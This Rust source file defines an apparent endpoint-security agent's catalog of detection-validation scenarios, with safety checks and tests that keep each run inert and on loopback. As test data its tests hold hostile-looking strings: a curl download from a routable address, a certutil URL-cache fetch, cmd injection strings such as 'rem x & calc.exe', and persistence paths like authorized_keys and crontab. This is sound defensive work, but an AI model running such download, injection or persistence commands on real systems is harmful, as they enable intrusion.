//! The compiled-in scenario catalog.
//!
//! Scenarios are data, compiled into the binary from `catalog.json`. Nothing a
//! backend sends can add a scenario, change what one runs or raise its risk
//! class: a command only names scenario ids (ADR B-0009).

use serde::{Deserialize, Serialize};
use std::net::Ipv4Addr;
use std::sync::OnceLock;

/// The catalog as shipped. Parsed and checked once; a malformed catalog is a
/// build defect caught by the tests, so the accessor panics instead of
/// silently running with no scenarios.
const CATALOG_JSON: &str = include_str!("../catalog.json");

/// Placeholder program: resolved to the first existing program named in the
/// scenario's `any_program:` requirement.
pub const REQUIRED_PROGRAM: &str = "$require";

/// Directories a scenario program may live in. Anything else is refused at
/// load time and in the tests.
pub const ALLOWED_PROGRAM_DIRS: &[&str] = &["/bin/", "/usr/bin/", "/sbin/", "/usr/sbin/"];

/// Directory an [`Step::ExecDecoy`] is written to (R1). Owned by the agent's
/// user, mode `0700`; created for the step and removed after it.
pub const DECOY_DIR: &str = "/dev/shm/trapd-validation";

/// Names a [`Step::StartupFile`] may create in [`DECOY_DIR`]: files a shell runs
/// when it starts. No shell looks for them there.
pub const STARTUP_FILES: &[&str] = &[
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".zshrc",
    ".zshenv",
    ".zprofile",
];

/// Files a [`Step::MarkerFile`] may create, relative to [`DECOY_DIR`]. Each has
/// the path of a file that grants access or starts a program elsewhere; below
/// [`DECOY_DIR`] no service looks for it.
pub const MARKER_FILES: &[&str] = &[
    ".ssh/authorized_keys",
    ".ssh/authorized_keys2",
    ".config/systemd/user/trapd-validation.service",
    ".config/systemd/user/trapd-validation.timer",
    "etc/crontab",
];

/// Real log directory. A command may name a path below it only when the
/// scenario requires that path to be absent (`absent:`).
const LOG_DIR: &str = "/var/log/";

/// Name of the memfd an [`Step::MemfdExec`] runs from (`/memfd:<name>`).
pub const MEMFD_NAME: &str = "trapd-validation";

/// The reserved test indicator (ADR B-0008, addendum on plan 6.7): a
/// loopback address no host routes off itself. The backend treats it as an
/// IOC only for validation-marked events, so a connect to it proves the IOC
/// matching path without a real indicator. Besides `127.0.0.1` the only
/// address a [`Step::ConnectLoopback`] may name.
pub const TEST_INDICATOR_IP: Ipv4Addr = Ipv4Addr::new(127, 77, 77, 77);

/// Longest timeout of an ordinary scenario.
pub const MAX_TIMEOUT_SECS: u64 = 60;
/// Longest timeout of a scenario with a [`Step::MemfdExec`]: it has to outlive
/// one memory-scan interval.
pub const MAX_MEMFD_TIMEOUT_SECS: u64 = 600;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct Catalog {
    pub catalog_version: u32,
    pub scenarios: Vec<Scenario>,
}

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, PartialOrd, Ord, Hash)]
#[serde(rename_all = "lowercase")]
pub enum Platform {
    Linux,
    Windows,
}

impl Platform {
    pub fn current() -> Option<Self> {
        if cfg!(target_os = "linux") {
            Some(Self::Linux)
        } else if cfg!(windows) {
            Some(Self::Windows)
        } else {
            None
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Linux => "linux",
            Self::Windows => "windows",
        }
    }
}

/// How a scenario proves a detection (spec K6).
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(rename_all = "snake_case")]
pub enum Method {
    /// A harmless command line that only carries the attack text.
    Carrier,
    /// One harmless real action (open and close, loopback connect).
    Behavior,
}

impl Method {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Carrier => "carrier",
            Self::Behavior => "behavior",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct Scenario {
    pub id: String,
    pub version: u32,
    pub platform: Platform,
    pub title: String,
    pub description: String,
    pub technique: String,
    pub tactic: String,
    /// 0 = R0 (no effect by construction), 1 = R1 (TRAPD-owned artefacts).
    pub risk: u8,
    pub method: Method,
    pub min_agent_version: String,
    pub timeout_secs: u64,
    /// Marked events the backend honours for one run of this scenario.
    pub event_budget: u32,
    /// Rule hits the backend records for one run of this scenario.
    pub hit_budget: u32,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub requires: Vec<String>,
    pub variants: Vec<Variant>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct Variant {
    pub steps: Vec<Step>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case", deny_unknown_fields)]
pub enum Step {
    /// `execve(program, [program, args...])` with an empty environment.
    Exec { program: String, args: Vec<String> },
    /// `open(path, O_RDONLY)` then `close`, done by a shell the runner starts
    /// (`/bin/sh -c ': < "$1"' sh <path>`): the file is opened and closed,
    /// never read.
    OpenClose { path: String },
    /// A TCP connect to `<addr>:<port>` that is closed again at once. `addr`
    /// is `127.0.0.1` (the default, left out of the JSON) or
    /// [`TEST_INDICATOR_IP`]; both are loopback, so nothing leaves the host.
    ConnectLoopback {
        port: u16,
        #[serde(default = "localhost", skip_serializing_if = "is_localhost")]
        addr: Ipv4Addr,
    },
    /// R1 only. The runner (not the child) writes a minimal static ELF that
    /// does nothing but `exit_group(0)` to `DECOY_DIR/<name>` (mode `0500`),
    /// executes it with `args` and removes it afterwards. Proves rules that
    /// look at where an image runs from (`/dev/shm/...`), never what it does.
    ExecDecoy { name: String, args: Vec<String> },
    /// R1 only. The runner (not the child) copies `program` into a sealed
    /// memfd and the child executes it from there (`/memfd:trapd-validation`)
    /// as `sh -c "sleep <memory-scan interval + hold_secs>; :"`, so the
    /// memfd-backed shell lives (waiting for `sleep`, which runs from disk)
    /// until at least one memory sweep has seen it. `program` must be
    /// `/bin/sh`: a multi-call binary (uutils coreutils, busybox applets
    /// looked up via the executable name) cannot run from a memfd, whose
    /// name is `memfd:trapd-validation`, while `sh` takes its name from argv.
    MemfdExec { program: String, hold_secs: u32 },
    /// R1 only. The child creates the empty file `DECOY_DIR/<name>`
    /// (`/bin/sh -c ': > "$1"' sh <path>`) and the runner removes it
    /// afterwards. `name` is one of [`STARTUP_FILES`]. The file stays empty
    /// and no shell reads it: only its name looks like a start-up file.
    StartupFile { name: String },
    /// R1 only. Like [`Step::StartupFile`] for a path with directories: the
    /// runner creates the directories, the child the empty file
    /// `DECOY_DIR/<path>`, and the runner removes all of it afterwards. `path`
    /// is one of [`MARKER_FILES`].
    MarkerFile { path: String },
}

fn localhost() -> Ipv4Addr {
    Ipv4Addr::LOCALHOST
}

fn is_localhost(addr: &Ipv4Addr) -> bool {
    *addr == Ipv4Addr::LOCALHOST
}

impl Step {
    /// The literal call, shown to operators ("what this scenario runs").
    pub fn describe(&self) -> String {
        match self {
            Self::Exec { program, args } => {
                let mut out = program.clone();
                for a in args {
                    out.push(' ');
                    if a.chars()
                        .any(|c| c.is_whitespace() || c == '"' || c == '\'')
                    {
                        out.push('\'');
                        out.push_str(&a.replace('\'', "'\\''"));
                        out.push('\'');
                    } else {
                        out.push_str(a);
                    }
                }
                out
            }
            Self::OpenClose { path } => format!("open(\"{path}\", O_RDONLY); close()"),
            Self::ConnectLoopback { port, addr } => format!("connect({addr}:{port}); close()"),
            Self::ExecDecoy { name, args } => {
                let mut out = Self::Exec {
                    program: format!("{DECOY_DIR}/{name}"),
                    args: args.clone(),
                }
                .describe();
                out.push_str(" (written by the agent: a minimal ELF that only calls exit_group(0); removed afterwards)");
                out
            }
            Self::MemfdExec { program, hold_secs } => format!(
                "memfd_create(\"{MEMFD_NAME}\"); copy {program}; fexecve(sh -c 'sleep <memory-scan interval + {hold_secs}>; :')"
            ),
            Self::StartupFile { name: file } | Self::MarkerFile { path: file } => format!(
                "open(\"{DECOY_DIR}/{file}\", O_WRONLY|O_CREAT|O_TRUNC); close() (stays empty; removed afterwards)"
            ),
        }
    }

    /// Whether the step leaves a TRAPD-owned artefact behind for its run
    /// (decoy file, memfd image, empty start-up or marker file): allowed only in risk class R1.
    pub fn needs_r1(&self) -> bool {
        matches!(
            self,
            Self::ExecDecoy { .. }
                | Self::MemfdExec { .. }
                | Self::StartupFile { .. }
                | Self::MarkerFile { .. }
        )
    }
}

/// The shipped catalog.
pub fn catalog() -> &'static Catalog {
    static CATALOG: OnceLock<Catalog> = OnceLock::new();
    CATALOG.get_or_init(|| {
        let catalog: Catalog =
            serde_json::from_str(CATALOG_JSON).expect("compiled-in validation catalog parses");
        if let Err(e) = check(&catalog) {
            panic!("compiled-in validation catalog is invalid: {e}");
        }
        catalog
    })
}

/// The raw shipped catalog, for the export binary and the backend seed.
pub fn catalog_json() -> &'static str {
    CATALOG_JSON
}

/// Look a scenario up by id.
pub fn scenario(id: &str) -> Option<&'static Scenario> {
    catalog().scenarios.iter().find(|s| s.id == id)
}

/// Whether `id` is a syntactically valid scenario id (`[a-z0-9._]{3,64}`).
pub fn is_valid_id(id: &str) -> bool {
    (3..=64).contains(&id.len())
        && id
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'.' || b == b'_')
}

fn is_documentation_or_loopback(ip: &str) -> bool {
    ip.starts_with("192.0.2.") || ip.starts_with("127.")
}

/// Structural and safety checks every catalog must pass.
pub fn check(catalog: &Catalog) -> Result<(), String> {
    let mut seen = std::collections::HashSet::new();
    for s in &catalog.scenarios {
        if !is_valid_id(&s.id) {
            return Err(format!("invalid scenario id {:?}", s.id));
        }
        if !seen.insert(s.id.as_str()) {
            return Err(format!("duplicate scenario id {}", s.id));
        }
        let prefix = match s.platform {
            Platform::Linux => "lnx.",
            Platform::Windows => "win.",
        };
        if !s.id.starts_with(prefix) {
            return Err(format!("{}: id must start with {prefix}", s.id));
        }
        if s.risk > 1 {
            return Err(format!("{}: risk class {} does not exist", s.id, s.risk));
        }
        let memfd = s
            .variants
            .iter()
            .flat_map(|v| &v.steps)
            .any(|st| matches!(st, Step::MemfdExec { .. }));
        let max_timeout = if memfd {
            MAX_MEMFD_TIMEOUT_SECS
        } else {
            MAX_TIMEOUT_SECS
        };
        if !(1..=max_timeout).contains(&s.timeout_secs) {
            return Err(format!("{}: timeout must be 1..={max_timeout} s", s.id));
        }
        if s.event_budget == 0 || s.event_budget > 256 || s.hit_budget == 0 || s.hit_budget > 64 {
            return Err(format!("{}: budgets out of range", s.id));
        }
        if !s.technique.starts_with('T') || s.technique.len() < 5 {
            return Err(format!(
                "{}: technique {:?} is not an ATT&CK id",
                s.id, s.technique
            ));
        }
        if s.variants.is_empty() || s.variants.len() > 8 {
            return Err(format!("{}: needs 1..=8 variants", s.id));
        }
        for v in &s.variants {
            if v.steps.is_empty() || v.steps.len() > 8 {
                return Err(format!("{}: a variant needs 1..=8 steps", s.id));
            }
            for step in &v.steps {
                check_step(s, step)?;
            }
        }
    }
    Ok(())
}

fn check_step(s: &Scenario, step: &Step) -> Result<(), String> {
    if step.needs_r1() && s.risk < 1 {
        return Err(format!(
            "{}: decoy, memfd, start-up and marker file steps need risk class R1",
            s.id
        ));
    }
    if step.needs_r1() && s.platform != Platform::Linux {
        return Err(format!(
            "{}: decoy, memfd, start-up and marker file steps are Linux-only",
            s.id
        ));
    }
    if s.platform == Platform::Windows {
        check_windows_step(s, step)?;
    }
    match step {
        Step::Exec { program, args } => {
            if program == REQUIRED_PROGRAM {
                let req = required_programs(s);
                if req.is_empty() {
                    return Err(format!(
                        "{}: $require without any_program requirement",
                        s.id
                    ));
                }
                for p in req {
                    check_program(s, p)?;
                }
            } else {
                check_program(s, program)?;
            }
            for a in args {
                check_text(s, a)?;
            }
            check_log_paths(s, args)?;
        }
        Step::OpenClose { path } => {
            if !path.starts_with('/') || path.contains("..") {
                return Err(format!("{}: open_close path must be absolute", s.id));
            }
        }
        Step::ConnectLoopback { port, addr } => {
            if *port == 0 {
                return Err(format!("{}: port 0", s.id));
            }
            if *addr != Ipv4Addr::LOCALHOST && *addr != TEST_INDICATOR_IP {
                return Err(format!(
                    "{}: connect_loopback may only reach 127.0.0.1 or the test indicator {TEST_INDICATOR_IP}, not {addr}",
                    s.id
                ));
            }
        }
        Step::ExecDecoy { name, args } => {
            let ok = (1..=32).contains(&name.len())
                && !name.starts_with('.')
                && name
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'_' || b == b'-');
            if !ok {
                return Err(format!(
                    "{}: decoy name {name:?} is not a plain file name",
                    s.id
                ));
            }
            for a in args {
                check_text(s, a)?;
            }
        }
        Step::MemfdExec { program, hold_secs } => {
            check_program(s, program)?;
            if program != "/bin/sh" {
                return Err(format!("{}: memfd steps run /bin/sh", s.id));
            }
            if !(1..=120).contains(hold_secs) {
                return Err(format!("{}: memfd hold must be 1..=120 s", s.id));
            }
        }
        Step::StartupFile { name } => {
            if !STARTUP_FILES.contains(&name.as_str()) {
                return Err(format!("{}: {name:?} is not a start-up file name", s.id));
            }
        }
        Step::MarkerFile { path } => {
            if !MARKER_FILES.contains(&path.as_str()) {
                return Err(format!("{}: {path:?} is not a marker file", s.id));
            }
        }
    }
    Ok(())
}

fn check_program(s: &Scenario, program: &str) -> Result<(), String> {
    let windows = s.platform == Platform::Windows;
    let ok = if windows {
        let p = program.to_ascii_lowercase();
        p.starts_with("%systemroot%\\system32\\")
    } else {
        ALLOWED_PROGRAM_DIRS.iter().any(|d| program.starts_with(d)) && !program.contains("..")
    };
    if ok {
        Ok(())
    } else {
        Err(format!(
            "{}: program {program:?} is outside the allowed directories",
            s.id
        ))
    }
}

/// Windows steps are plain `exec`s of a System32 program. Arguments never
/// contain a double quote (the runner quotes arguments with spaces as a whole).
/// A `cmd.exe` step is exactly the carrier `cmd.exe /D /C "rem <text>"`, and
/// `<text>` holds none of cmd's operators, so nothing after `rem` can run.
fn check_windows_step(s: &Scenario, step: &Step) -> Result<(), String> {
    let Step::Exec { program, args } = step else {
        return Err(format!("{}: Windows scenarios only use exec steps", s.id));
    };
    if program == REQUIRED_PROGRAM {
        return Err(format!("{}: $require is Linux-only", s.id));
    }
    if args.iter().any(|a| a.contains('"')) {
        return Err(format!("{}: Windows arguments may not quote", s.id));
    }
    if program.to_ascii_lowercase().ends_with("\\cmd.exe") {
        let text = match args.as_slice() {
            [d, c, body] if d == "/D" && c == "/C" => body.strip_prefix("rem "),
            _ => None,
        };
        let Some(text) = text else {
            return Err(format!("{}: cmd.exe only as /D /C \"rem <text>\"", s.id));
        };
        if text.trim_start().starts_with("/?")
            || text
                .chars()
                .any(|c| matches!(c, '&' | '|' | '<' | '>' | '^' | '%' | '!' | '\n' | '\r'))
        {
            return Err(format!("{}: carrier text contains a cmd operator", s.id));
        }
    }
    Ok(())
}

/// Every IPv4-looking token in an argument must be a documentation
/// (192.0.2.0/24) or loopback address: a carrier never names a routable host.
fn check_text(s: &Scenario, text: &str) -> Result<(), String> {
    for token in text.split(|c: char| !(c.is_ascii_digit() || c == '.')) {
        let parts: Vec<&str> = token.split('.').collect();
        if parts.len() == 4
            && parts
                .iter()
                .all(|p| !p.is_empty() && p.parse::<u8>().is_ok())
            && !is_documentation_or_loopback(token)
        {
            return Err(format!("{}: address {token} is routable", s.id));
        }
    }
    Ok(())
}

/// A command that names a path below [`LOG_DIR`] never reaches a log: it starts
/// with `--version`, which ends it before it opens anything, and the path is
/// one the scenario requires to be absent. (The text of a carrier is one
/// argument that starts with `: '`, not with the path.)
fn check_log_paths(s: &Scenario, args: &[String]) -> Result<(), String> {
    for path in args.iter().filter(|a| a.starts_with(LOG_DIR)) {
        let inert = args.first().is_some_and(|a| a == "--version")
            && !path.contains("..")
            && required_absent(s).contains(&path.as_str());
        if !inert {
            return Err(format!(
                "{}: {path} needs --version first and an absent: requirement",
                s.id
            ));
        }
    }
    Ok(())
}

/// Programs listed in an `any_program:` requirement.
pub fn required_programs(s: &Scenario) -> Vec<&str> {
    s.requires
        .iter()
        .filter_map(|r| r.strip_prefix("any_program:"))
        .flat_map(|list| list.split(','))
        .filter(|p| !p.is_empty())
        .collect()
}

/// Paths listed in `absent:` requirements: the scenario does not run while one
/// of them exists.
pub fn required_absent(s: &Scenario) -> Vec<&str> {
    s.requires
        .iter()
        .filter_map(|r| r.strip_prefix("absent:"))
        .collect()
}

/// Files listed in `file:` requirements.
pub fn required_files(s: &Scenario) -> Vec<&str> {
    s.requires
        .iter()
        .filter_map(|r| r.strip_prefix("file:"))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn shipped_catalog_is_valid() {
        let c = catalog();
        assert!(c.catalog_version >= 1);
        assert!(!c.scenarios.is_empty());
        check(c).unwrap();
    }

    #[test]
    fn r0_scenarios_write_nothing_and_name_no_routable_host() {
        for s in &catalog().scenarios {
            if s.risk != 0 {
                continue;
            }
            for v in &s.variants {
                for step in &v.steps {
                    if let Step::Exec { args, .. } = step {
                        for a in args {
                            // Shell redirections outside the quoted carrier text
                            // would write. Only the part after the closing quote
                            // of `: '...'` is executable.
                            let executable = a.rsplit_once("';").map(|(_, rest)| rest).unwrap_or(a);
                            assert!(
                                !executable.contains('>'),
                                "{}: executable part writes: {a}",
                                s.id
                            );
                        }
                    }
                }
            }
        }
    }

    #[test]
    fn carrier_text_is_only_an_argument_of_the_noop() {
        for s in &catalog().scenarios {
            for v in &s.variants {
                for step in &v.steps {
                    if let Step::Exec { program, args } = step {
                        if program == "/bin/sh" {
                            assert_eq!(args.len(), 2, "{}", s.id);
                            assert_eq!(args[0], "-c");
                            let body = &args[1];
                            // `: '<text>'; sleep 4; :`. Inside single quotes the
                            // shell expands nothing; the trailing `:` keeps the
                            // shell from exec-replacing itself with `sleep`,
                            // which would lose its command line before a
                            // polling sensor sees it.
                            assert!(body.starts_with(": '"), "{}: {body}", s.id);
                            let (_, rest) = body.rsplit_once("';").expect("closing quote");
                            assert_eq!(rest.trim(), "sleep 4; :", "{}: {body}", s.id);
                            let quoted = &body[3..body.len() - rest.len() - 2];
                            assert!(!quoted.contains('\''), "{}: {body}", s.id);
                        }
                    }
                }
            }
        }
    }

    #[test]
    fn rejects_unsafe_catalogs() {
        let mut c = catalog().clone();
        c.scenarios[0].variants[0].steps = vec![Step::Exec {
            program: "/tmp/x".into(),
            args: vec![],
        }];
        assert!(check(&c).is_err());

        let mut c = catalog().clone();
        c.scenarios[0].variants[0].steps = vec![Step::Exec {
            program: "/bin/sh".into(),
            args: vec!["-c".into(), ": \"curl http://8.8.8.8/x\"; sleep 4".into()],
        }];
        assert!(check(&c).is_err());

        let mut c = catalog().clone();
        let dup = c.scenarios[0].clone();
        c.scenarios.push(dup);
        assert!(check(&c).is_err());

        let mut c = catalog().clone();
        c.scenarios[0].risk = 2;
        assert!(check(&c).is_err());
    }

    fn first_r0() -> (Catalog, usize) {
        let c = catalog().clone();
        let i = c.scenarios.iter().position(|s| s.risk == 0).unwrap();
        (c, i)
    }

    #[test]
    fn artefact_steps_need_r1_and_safe_names() {
        let decoy = |name: &str| Step::ExecDecoy {
            name: name.into(),
            args: vec![],
        };
        let (mut c, i) = first_r0();
        c.scenarios[i].variants[0].steps = vec![decoy("x")];
        assert!(check(&c).unwrap_err().contains("R1"));
        c.scenarios[i].risk = 1;
        check(&c).unwrap();
        for bad in ["", "../x", "a/b", ".hidden", "x y", &"a".repeat(33)] {
            c.scenarios[i].variants[0].steps = vec![decoy(bad)];
            assert!(check(&c).is_err(), "{bad:?}");
        }
        c.scenarios[i].variants[0].steps = vec![Step::ExecDecoy {
            name: "x".into(),
            args: vec!["http://8.8.8.8/x".into()],
        }];
        assert!(check(&c).is_err());

        let startup = |name: &str| Step::StartupFile { name: name.into() };
        let (mut c, i) = first_r0();
        c.scenarios[i].variants[0].steps = vec![startup(".profile")];
        assert!(check(&c).unwrap_err().contains("R1"));
        c.scenarios[i].risk = 1;
        for name in STARTUP_FILES {
            c.scenarios[i].variants[0].steps = vec![startup(name)];
            check(&c).unwrap();
        }
        for bad in [
            "",
            "x",
            ".bash_history",
            "../.profile",
            "/root/.profile",
            ".profile/x",
        ] {
            c.scenarios[i].variants[0].steps = vec![startup(bad)];
            assert!(check(&c).is_err(), "{bad:?}");
        }

        let marker = |path: &str| Step::MarkerFile { path: path.into() };
        let (mut c, i) = first_r0();
        c.scenarios[i].variants[0].steps = vec![marker("etc/crontab")];
        assert!(check(&c).unwrap_err().contains("R1"));
        c.scenarios[i].risk = 1;
        for path in MARKER_FILES {
            c.scenarios[i].variants[0].steps = vec![marker(path)];
            check(&c).unwrap();
        }
        for bad in [
            "",
            "/etc/crontab",
            "../etc/crontab",
            "etc/../etc/crontab",
            "etc/cron.d/x",
            "/root/.ssh/authorized_keys",
        ] {
            c.scenarios[i].variants[0].steps = vec![marker(bad)];
            assert!(check(&c).is_err(), "{bad:?}");
        }

        let memfd = |program: &str, hold_secs| Step::MemfdExec {
            program: program.into(),
            hold_secs,
        };
        let (mut c, i) = first_r0();
        c.scenarios[i].variants[0].steps = vec![memfd("/bin/sh", 30)];
        assert!(check(&c).is_err());
        c.scenarios[i].risk = 1;
        c.scenarios[i].timeout_secs = MAX_MEMFD_TIMEOUT_SECS;
        check(&c).unwrap();
        c.scenarios[i].timeout_secs = MAX_MEMFD_TIMEOUT_SECS + 1;
        assert!(check(&c).is_err());
        c.scenarios[i].timeout_secs = 300;
        c.scenarios[i].variants[0].steps = vec![memfd("/tmp/sleep", 30)];
        assert!(check(&c).is_err());
        c.scenarios[i].variants[0].steps = vec![memfd("/bin/sleep", 30)];
        assert!(check(&c).is_err());
        c.scenarios[i].variants[0].steps = vec![memfd("/bin/sh", 0)];
        assert!(check(&c).is_err());
        // Without a memfd step the long timeout is refused.
        c.scenarios[i].variants[0].steps = vec![decoy("x")];
        assert!(check(&c).is_err());
    }

    #[test]
    fn marker_files_stay_below_the_decoy_directory() {
        for path in MARKER_FILES {
            assert!(
                path.split('/')
                    .all(|c| !c.is_empty() && c != "." && c != ".."),
                "{path}"
            );
            assert!(Step::MarkerFile {
                path: (*path).into()
            }
            .describe()
            .starts_with(&format!("open(\"{DECOY_DIR}/{path}\"")));
        }
    }

    #[test]
    fn commands_reach_no_existing_log() {
        let (mut c, i) = first_r0();
        let absent = "/var/log/trapd-validation.absent";
        let run = |args: &[&str]| {
            vec![Step::Exec {
                program: "/usr/bin/truncate".into(),
                args: args.iter().map(|a| a.to_string()).collect(),
            }]
        };
        c.scenarios[i].requires = vec![format!("absent:{absent}")];
        c.scenarios[i].variants[0].steps = run(&["--version", "-c", absent]);
        check(&c).unwrap();
        for bad in [
            &["-c", absent][..],
            &["-c", absent, "--version"],
            &["--version", "/var/log/syslog"],
            &["--version", absent, "/var/log/auth.log"],
        ] {
            c.scenarios[i].variants[0].steps = run(bad);
            assert!(check(&c).is_err(), "{bad:?}");
        }
        c.scenarios[i].requires.clear();
        c.scenarios[i].variants[0].steps = run(&["--version", "-c", absent]);
        assert!(check(&c).is_err(), "without the requirement");
    }

    #[test]
    fn r0_has_no_artefact_steps() {
        for s in &catalog().scenarios {
            let artefacts = s.variants.iter().flat_map(|v| &v.steps).any(Step::needs_r1);
            assert!(!artefacts || s.risk == 1, "{}", s.id);
        }
    }

    #[test]
    fn windows_carriers_cannot_run_their_text() {
        let carrier = |body: &str| Step::Exec {
            program: "%SystemRoot%\\System32\\cmd.exe".into(),
            args: vec!["/D".into(), "/C".into(), body.into()],
        };
        let mut c = catalog().clone();
        let i = c
            .scenarios
            .iter()
            .position(|s| s.platform == Platform::Windows)
            .expect("a Windows scenario");
        c.scenarios[i].variants[0].steps =
            vec![carrier("rem certutil -urlcache http://192.0.2.1/x")];
        check(&c).unwrap();
        for bad in [
            "rem x & calc.exe",
            "rem x | calc.exe",
            "rem x > C:\\out.txt",
            "rem %COMSPEC%",
            "rem x ^& calc",
            "rem /?",
            "echo x",
            "rem \"x\"",
        ] {
            c.scenarios[i].variants[0].steps = vec![carrier(bad)];
            assert!(check(&c).is_err(), "{bad}");
        }
        c.scenarios[i].variants[0].steps = vec![Step::Exec {
            program: "%SystemRoot%\\System32\\cmd.exe".into(),
            args: vec!["/C".into(), "rem x".into()],
        }];
        assert!(check(&c).is_err(), "without /D (AutoRun)");
        c.scenarios[i].variants[0].steps = vec![Step::OpenClose {
            path: "/etc/x".into(),
        }];
        assert!(check(&c).is_err());
    }

    #[test]
    fn loopback_connects_reach_only_localhost_or_the_test_indicator() {
        let connect = |addr: Ipv4Addr| Step::ConnectLoopback { port: 9, addr };
        let (mut c, i) = first_r0();
        for ok in [Ipv4Addr::LOCALHOST, TEST_INDICATOR_IP] {
            c.scenarios[i].variants[0].steps = vec![connect(ok)];
            check(&c).unwrap();
        }
        for bad in [
            Ipv4Addr::new(127, 0, 0, 2),
            Ipv4Addr::new(127, 77, 77, 78),
            Ipv4Addr::new(192, 0, 2, 1),
            Ipv4Addr::new(8, 8, 8, 8),
            Ipv4Addr::UNSPECIFIED,
        ] {
            c.scenarios[i].variants[0].steps = vec![connect(bad)];
            assert!(check(&c).is_err(), "{bad}");
        }
        assert!(TEST_INDICATOR_IP.is_loopback());
    }

    #[test]
    fn loopback_address_defaults_to_localhost_and_round_trips() {
        let plain: Step = serde_json::from_str(r#"{"connect_loopback":{"port":9}}"#).unwrap();
        assert_eq!(
            plain,
            Step::ConnectLoopback {
                port: 9,
                addr: Ipv4Addr::LOCALHOST
            }
        );
        assert_eq!(
            serde_json::to_string(&plain).unwrap(),
            r#"{"connect_loopback":{"port":9}}"#
        );
        let test: Step =
            serde_json::from_str(r#"{"connect_loopback":{"port":9,"addr":"127.77.77.77"}}"#)
                .unwrap();
        assert_eq!(test.describe(), "connect(127.77.77.77:9); close()");
        assert_eq!(
            serde_json::to_string(&test).unwrap(),
            r#"{"connect_loopback":{"port":9,"addr":"127.77.77.77"}}"#
        );
        assert!(serde_json::from_str::<Step>(
            r#"{"connect_loopback":{"port":9,"addr":"localhost"}}"#
        )
        .is_err());
    }

    #[test]
    fn the_test_indicator_scenario_is_r0_and_connects_to_the_indicator() {
        let s = scenario("lnx.ioc.test_indicator").expect("scenario shipped");
        assert_eq!(s.risk, 0);
        assert_eq!(s.platform, Platform::Linux);
        for v in &s.variants {
            assert_eq!(
                v.steps,
                [Step::ConnectLoopback {
                    port: 9,
                    addr: TEST_INDICATOR_IP
                }]
            );
        }
    }

    #[test]
    fn ids() {
        assert!(is_valid_id("lnx.exec.revshell_dev_tcp"));
        assert!(!is_valid_id("LNX.exec"));
        assert!(!is_valid_id("a"));
        assert!(!is_valid_id("lnx exec"));
        assert!(!is_valid_id(&"a".repeat(65)));
    }

    #[test]
    fn describe_quotes_arguments() {
        let s = Step::Exec {
            program: "/bin/sh".into(),
            args: vec!["-c".into(), ": \"a b\"; sleep 4".into()],
        };
        assert_eq!(s.describe(), "/bin/sh -c ': \"a b\"; sleep 4'");
        assert_eq!(
            Step::OpenClose {
                path: "/etc/shadow".into()
            }
            .describe(),
            "open(\"/etc/shadow\", O_RDONLY); close()"
        );
        assert!(Step::ExecDecoy {
            name: "x".into(),
            args: vec![]
        }
        .describe()
        .starts_with("/dev/shm/trapd-validation/x (written by the agent"));
        assert_eq!(
            Step::MemfdExec {
                program: "/bin/sh".into(),
                hold_secs: 30
            }
            .describe(),
            "memfd_create(\"trapd-validation\"); copy /bin/sh; fexecve(sh -c 'sleep <memory-scan interval + 30>; :')"
        );
    }
}
